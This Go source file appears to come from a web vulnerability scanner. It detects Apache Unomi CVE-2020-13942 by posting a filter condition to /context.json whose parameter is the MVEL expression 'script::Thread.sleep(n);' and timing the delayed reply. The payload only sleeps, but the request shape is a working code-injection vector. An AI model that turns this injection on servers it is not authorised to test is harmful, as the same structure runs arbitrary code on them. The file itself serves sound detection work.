package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Unomi{}) }

const ruleUnomi = "app.unomi.cve-2020-13942"

// Unomi checks Apache Unomi for CVE-2020-13942 (before 1.5.2): a
// condition sent to /context.json, the public endpoint sites' pages call,
// whose parameter is written "script::..." is run as an MVEL expression
// (CVE-2020-11975's fix covered only OGNL), so anyone runs code on the
// server.
//
// It asks /context.json for a session (an answer naming its profileId and
// sessionId is Unomi), then sends a filter whose condition's parameter is
// script::Thread.sleep(n): the answer delayed as asked (a 0 control, the
// delay doubled, inject.ConfirmDelay) means the expression ran. Every
// request uses the profile and session of the first, so nothing more is
// stored than one visitor's. 1.5.2 doesn't run expressions from requests.
type Unomi struct{}

func (Unomi) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.unomi",
		Name: "Apache Unomi MVEL expression injection (CVE-2020-13942)",
		Description: "On Unomi (/context.json), sends a condition whose parameter is script::Thread.sleep(n): the " +
			"answer delayed as asked (confirmed with a control and the delay doubled) means anyone runs code on it. " +
			"One visitor's profile and session are stored.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "unomi", "java", "rce", "injection"},
		Rules:         []string{ruleUnomi},
	}
}

func (Unomi) Run(ctx context.Context, env *engine.Env) error {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/context.json"}).String()
	session := "yw" + strings.ToLower(inject.Letters(12))
	profile := ""
	var last *httpx.Exchange
	post := func(ctx context.Context, body map[string]any) (*httpx.Exchange, error) {
		body["sessionId"] = session
		b, _ := json.Marshal(body)
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(b))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "application/json")
		if profile != "" {
			req.Header.Set("Cookie", "context-profile-id="+profile)
		}
		return env.HTTP.Do(req)
	}
	first, err := post(ctx, map[string]any{})
	if err != nil || first.Response.StatusCode != http.StatusOK {
		return nil
	}
	var ans struct {
		ProfileID string `json:"profileId"`
		SessionID string `json:"sessionId"`
	}
	if json.Unmarshal(first.Body, &ans) != nil || ans.ProfileID == "" || ans.SessionID != session {
		return nil // not Unomi
	}
	profile = ans.ProfileID
	script := func(secs int) string { return fmt.Sprintf("script::Thread.sleep(%d);", secs*1000) }
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		ex, err := post(ctx, map[string]any{"filters": []any{map[string]any{"id": "yawast", "filters": []any{
			map[string]any{"condition": map[string]any{"type": "profilePropertyCondition",
				"parameterValues": map[string]any{"": script(secs)}}}}}}})
		if err != nil {
			return 0, err
		}
		last = ex
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return nil
	}
	ev := last.Evidence()
	ev.Payload = script(res.Seconds)
	ev.Highlight = "script::"
	ev.Related = append(ev.Related, first.Exchange("Unomi's answer to a session"))
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed),
		"shown": fmt.Sprintf("a condition's parameter written script::Thread.sleep(n) delayed /context.json's answer as asked "+
			"(%v, with controls and the delay doubled): Unomi ran it as MVEL", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleUnomi, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "filters.condition.parameterValues", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
